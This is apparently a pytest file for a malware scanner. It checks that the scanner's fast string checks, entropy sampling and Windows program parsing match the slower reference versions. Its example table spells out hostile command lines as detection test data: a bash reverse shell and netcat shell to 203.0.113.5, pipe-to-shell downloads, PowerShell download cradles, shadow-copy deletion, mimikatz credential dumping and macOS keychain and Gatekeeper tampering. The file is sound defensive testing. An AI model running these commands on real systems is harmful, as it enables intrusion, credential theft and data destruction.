"""The faster string checks, entropy and Windows program parsing find what the slow ones found."""
import base64
import gc
import math
import os
import random
import re
from collections import Counter

import pytest

from zscan import analysis

from samples import build_pe, CODE_RX, DATA_RW

# One example per string check, as it appears in real attacks or install instructions.
EXAMPLES = {
    "PowerShell encoded command": b"powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0A ",
    "PowerShell Invoke-Expression": b"$s = 'x'; IEX ($s)",
    "PowerShell download cradle": b"(New-Object Net.WebClient).DownloadString('http://example.com/a')",
    "Script download call": b"$c.DownloadFile ('http://example.com/a', 'a')",
    "Shadow copy deletion (ransomware trait)": b"vssadmin.exe delete shadows /all /quiet",
    "Disables Windows recovery": b"bcdedit /set {default} recoveryenabled No",
    "Event log clearing": b"wevtutil cl System",
    "Registry Run-key persistence": b"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
    "Scheduled task creation": b"schtasks /create /tn updater /tr x.exe",
    "Pipe-to-shell download": b"curl -fsSL https://example.com/install.sh | bash",
    "Pipe-to-shell download from a raw IP address": b"wget -qO- http://203.0.113.5/x.sh | sh",
    "Bash reverse shell": b"bash -i >& /dev/tcp/203.0.113.5/4444 0>&1",
    "Netcat command execution": b"nc -e /bin/sh 203.0.113.5 4444",
    "Credential dumping tool reference": b"mimikatz # sekurlsa::logonpasswords",
    "Crypto-miner pool URL": b"stratum+tcp://pool.example.com:3333",
    "Ransom note wording": b"YOUR FILES HAVE BEEN ENCRYPTED",
    "URL with raw IP address": b"http://203.0.113.5:8080/payload",
    "Tor .onion address": b"visit abcdefghijklmnop2345.onion now",
    "AppleScript dialog that asks for a password":
        b'display dialog "Enter your password" default answer "" with hidden answer',
    "Checks a Mac account password (dscl -authonly)": b"dscl . -authonly \"$USER\" \"$pw\"",
    "Reads a browser's key from the Mac keychain": b"security find-generic-password -ws 'Chrome Safe Storage'",
    "Turns off Gatekeeper, the Mac's app check": b"sudo spctl --master-disable",
    "Removes the Mac's download quarantine mark": b"xattr -r -d com.apple.quarantine /Applications/X.app",
    "Reads or edits the Mac privacy database (TCC.db)": b"~/Library/Application Support/com.apple.TCC/TCC.db",
    "Batch file that unpacks a cabinet from itself": b'cls && extrac32 /y "%~f0" "%tmp%\\x.exe"',
    "Large base64 blob": base64.b64encode(random.Random(1).randbytes(300)),
}


def titles(data):
    return [f.title for f in analysis.string_findings(data)]


def test_every_check_has_an_example():
    names = [t for _, t, _, _ in analysis.SUSPICIOUS_PATTERNS + analysis.CASE_SENSITIVE_PATTERNS]
    assert sorted(names) == sorted(EXAMPLES)


@pytest.mark.parametrize("title", sorted(EXAMPLES))
def test_each_check_finds_its_example(title):
    noise = random.Random(title).randbytes(5000).replace(b".onion", b"")
    assert title in titles(noise + b"\n" + EXAMPLES[title] + b"\n" + noise)


def test_words_are_in_every_example():
    """Each check runs only on a file holding one of its words, so every example must hold one."""
    for regex, title, _, words in analysis.SUSPICIOUS_PATTERNS:
        if words:
            assert any(w in EXAMPLES[title].lower() for w in words), title
            assert all(w == w.lower() for w in words), title


# Checks with several words: each of these holds only one of them, and must still be found.
ALTERNATIVES = {
    "PowerShell Invoke-Expression": [b"iex ($payload)", b"Invoke-Expression $payload"],
    "Pipe-to-shell download": [b"curl -s https://example.com/i | sh", b"wget -O- https://example.com/i | bash"],
    "Pipe-to-shell download from a raw IP address": [b"curl http://203.0.113.5/i | sh",
                                                     b"wget -qO- http://203.0.113.5/i | sh"],
    "Credential dumping tool reference": [b"mimikatz.exe", b"sekurlsa::logonpasswords"],
}


@pytest.mark.parametrize("title", sorted(ALTERNATIVES))
def test_each_word_alone_is_enough(title):
    words = next(w for _, t, _, w in analysis.SUSPICIOUS_PATTERNS if t == title)
    assert len(words) == len(ALTERNATIVES[title])
    for example, word in zip(ALTERNATIVES[title], words):
        assert [w for w in words if w in example.lower()] == [word]
        assert title in titles(example)


# ---------------------------------------------------------------- the same as before

ORIGINAL_NETCAT = rb"\bnc(?:at)?\s+-[ec]\s"


def reference(data):
    """The string checks as they were before: every pattern searched through the whole file."""
    out = []
    lowered = data.lower()
    for regex, title, sev, _ in analysis.SUSPICIOUS_PATTERNS:
        rx = re.compile(ORIGINAL_NETCAT if title == "Netcat command execution" else regex)
        m = rx.search(lowered)
        if m:
            out.append((title, sev, data[m.start():m.start() + 80]))
    for regex, title, sev, _ in analysis.CASE_SENSITIVE_PATTERNS:
        for i, m in enumerate(re.compile(regex).finditer(data)):
            if analysis._looks_like_base64(m.group()):
                out.append((title, sev, data[m.start():m.start() + 80]))
                break
            if i >= 20:
                break
    return [(t, s, f"e.g. {snippet.decode('latin-1', 'replace')!r}") for t, s, snippet in out]


def fast(data):
    return [(f.title, f.severity, f.detail) for f in analysis.string_findings(data)]


def _b64(rnd, n):
    return base64.b64encode(rnd.randbytes(n))


def _pieces(rnd):
    """Things the checks find, things they almost find, and noise."""
    letters = b"abcdefghijklmnopqrstuvwxyz234567"
    label = lambda n: bytes(rnd.choice(letters) for _ in range(n))    # noqa: E731
    yield from EXAMPLES.values()
    yield from (b"xnc -e sh ", b"_nc -c sh ", b"9nc -e sh ", b"-nc -e sh ", b"NC -E sh ", b"ncat\t-c sh ",
                b"once -e ", b"nc-e ", b"nc  -ex ", b"\nnc -c\n")
    for n in (15, 16, 40, 56, 57, 70):
        for before, after in ((b" ", b" "), (b"x", b" "), (b"-", b"."), (b".", b"s"), (b"\n", b"")):
            yield before + label(n) + b".onion" + after
    yield b".onion" * rnd.randint(1, 50)
    for n in (177, 180, 181, 182, 183, 190):         # 236 to 256 base64 letters
        b = _b64(rnd, n)
        yield b
        yield b.rstrip(b"=")
    yield b"ABCD" * 80                               # a lookup table, not base64
    yield b"JJJJKKKKLLLL" * 30
    yield b"\r\n".join(_b64(rnd, 600)[i:i + 76] for i in range(0, 800, 76))   # wrapped: no run of 240
    yield rnd.randbytes(rnd.randint(0, 3000))
    yield bytes(rnd.randint(0, 300))


@pytest.mark.parametrize("seed", range(150))
def test_same_findings_as_the_plain_patterns(seed):
    rnd = random.Random(seed)
    pieces = list(_pieces(rnd))
    seps = [b" ", b"\n", b"\0", b"", b"\xff", b"<", b"="]
    data = b"".join(rnd.choice(pieces) + rnd.choice(seps) for _ in range(rnd.randint(1, 40)))
    assert fast(data) == reference(data)


def test_many_base64_lookalikes_before_the_real_one():
    real = _b64(random.Random(2), 300)
    for fakes in (20, 21, 25):
        data = b" ".join([b"ABCD" * 80] * fakes + [real])
        assert fast(data) == reference(data)
    assert "Large base64 blob" in titles(b" ".join([b"ABCD" * 80] * 20 + [real]))
    assert "Large base64 blob" not in titles(b" ".join([b"ABCD" * 80] * 21 + [real]))


def test_onion_after_many_mentions():
    """Past the first 1,000 mentions the pattern scans the rest itself, finding the same address."""
    for mentions in (999, 1000, 1001, 3000):
        data = b"see .onion; " * mentions + b"the site is abcdefghijklmnop.onion"
        assert fast(data) == reference(data)
        assert "Tor .onion address" in titles(data)


@pytest.mark.parametrize("seed", range(20))
def test_netcat_pattern_is_the_word_boundary_one(seed):
    rnd = random.Random(seed)
    new = re.compile(next(r for r, t, _, _ in analysis.SUSPICIOUS_PATTERNS if t == "Netcat command execution"))
    old = re.compile(ORIGINAL_NETCAT)
    alphabet = b"anc t-ec_9x\n\t."
    for _ in range(500):
        s = bytes(rnd.choice(alphabet) for _ in range(rnd.randint(0, 14)))
        a, b = new.search(s), old.search(s)
        assert (a and a.span()) == (b and b.span()), s


# ---------------------------------------------------------------- entropy

def exact(data):
    n = len(data)
    return -sum((c / n) * math.log2(c / n) for c in Counter(data).values()) if n else 0.0


def test_entropy_is_exact_up_to_1_mib():
    data = os.urandom(analysis.ENTROPY_EXACT)
    assert analysis.shannon_entropy(data) == pytest.approx(exact(data), abs=1e-9)


def _paged(page, used, pages):
    return (os.urandom(used) + bytes(page - used)) * pages


BIG = {
    "random": lambda: os.urandom(3 << 20),
    "zeros then random": lambda: bytes(2 << 20) + os.urandom(2 << 20),
    "text": lambda: (b"the quick brown fox jumps over the lazy dog\n" * 120_000),
    "pixels": lambda: bytes([7, 200, 0]) * (1 << 20),
    # Built from 4 KiB pages: evenly spaced pieces would all land at the start of a page.
    "4 KiB pages, 16 MiB": lambda: _paged(4096, 256, 4096),
    "4 KiB pages, 4 MiB": lambda: _paged(4096, 256, 1024),
    "1 KiB records": lambda: _paged(1024, 64, 4096),
    "64 KiB blocks": lambda: _paged(65536, 4096, 64),
}


@pytest.mark.parametrize("kind", sorted(BIG))
def test_entropy_of_big_inputs_is_close(kind):
    data = BIG[kind]()
    assert len(data) > analysis.ENTROPY_EXACT
    assert analysis.shannon_entropy(data) == pytest.approx(exact(data), abs=0.03)


def test_big_inputs_are_measured_on_a_1_mib_sample(monkeypatch):
    seen = []
    real = analysis.Counter
    monkeypatch.setattr(analysis, "Counter", lambda d: seen.append(len(d)) or real(d))
    data = os.urandom(9 << 20)
    first = analysis.shannon_entropy(data)
    assert seen == [analysis.ENTROPY_PIECES * analysis.ENTROPY_PIECE] == [1 << 20]
    assert analysis.shannon_entropy(data) == first        # the same file always gives the same value


# ---------------------------------------------------------------- Windows programs

def test_pe_checks_read_only_the_tables_they_use(monkeypatch):
    """No relocations, resources or exception table, and no full garbage collection per file."""
    pefile = pytest.importorskip("pefile")
    for name in ("parse_exceptions_directory", "parse_relocations_directory", "parse_resources_directory",
                 "parse_debug_directory", "parse_rich_header"):
        monkeypatch.setattr(pefile.PE, name, lambda *a, **k: pytest.fail("parsed a table no check uses"))
    collected = []
    monkeypatch.setattr(gc, "collect", lambda *a: collected.append(1) or 0)
    data = build_pe([(b".text", b"\x90" * 300 + b"\xc3", CODE_RX), (b".data", b"hello" * 50, DATA_RW)],
                    imports={"KERNEL32.dll": ["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"]},
                    exports=["xlAutoOpen"], dll=True)
    found = [f.title for f in analysis.pe_findings(data)]
    assert "Imports suggest process injection" in found
    assert "Excel add-in (XLL): Excel runs its code when the file is opened" in found
    assert analysis.appended_data(data) is None
    assert collected == []


def test_entropy_only_for_code_sections(monkeypatch):
    pytest.importorskip("pefile")
    measured = []
    real = analysis.shannon_entropy
    monkeypatch.setattr(analysis, "shannon_entropy", lambda d: measured.append(len(d)) or real(d))
    packed = os.urandom(8192)
    data = build_pe([(b".text", packed, CODE_RX), (b".rsrc", os.urandom(50_000), DATA_RW)])
    found = analysis.pe_findings(data)
    assert [f.title for f in found if "High-entropy" in f.title] == ["High-entropy code section '.text'"]
    assert measured == [len(packed)]
